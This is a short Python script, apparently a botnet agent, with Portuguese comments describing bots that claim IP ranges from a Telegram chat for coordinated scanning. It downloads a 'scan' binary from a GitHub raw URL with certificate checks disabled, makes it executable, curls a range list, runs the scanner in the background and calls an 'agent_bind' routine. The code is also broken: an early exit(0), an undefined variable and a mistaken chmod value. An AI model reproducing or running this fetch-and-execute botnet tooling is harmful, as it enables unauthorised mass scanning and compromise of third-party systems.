import requests
import os , subprocess

from recv import  agent_bind



def    bot() :


  bot_name  =  subprocess.getoutput('uname -n')
 
  print(f'o bot {bot_name} vai pega o range de ip unico no telegram e  apaga esse range de ip do chat')
  print('para que os outros bot nao pegue / e scanei o mesmo range de ip pesando') 
  print('o bot tem que pega sempre pega o range de ip mais recente no chat e depois deleta ou sobrecrever ')
  print('esse range de ip / msg ') 
  




bot()






exit(0)



url='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'

       



scan_byte = requests.get(url, timeout=10, verify=False)
 
sb = open('/tmp/scan', 'wb')
sb.write(scan_byte.content)
sb.close()  #close fd
os.chmod('/tmp/scan', 777)

os.system(f'curl -L -k    -o /tmp/range.txt    {ip_cidr}')

os.system('cd /tmp ; timeout 100  ./scan  &')


  
agent_bind()
 


